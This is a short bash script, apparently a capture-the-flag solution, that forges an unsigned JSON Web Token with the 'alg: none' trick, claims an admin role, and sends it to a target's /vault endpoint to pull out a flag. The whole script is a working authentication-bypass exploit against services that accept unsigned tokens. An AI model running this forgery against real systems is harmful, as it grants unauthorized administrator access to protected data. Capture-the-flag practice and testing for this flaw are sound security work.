#!/usr/bin/env bash
# usage: solve.sh http://host:port
set -euo pipefail
b64url() { printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
token="$(b64url '{"alg":"none","typ":"JWT"}').$(b64url '{"user":"guest","role":"admin"}')."
curl -sS -H "Authorization: Bearer $token" "$1/vault" | grep -oE 'FLAG\{[^}<]+\}'
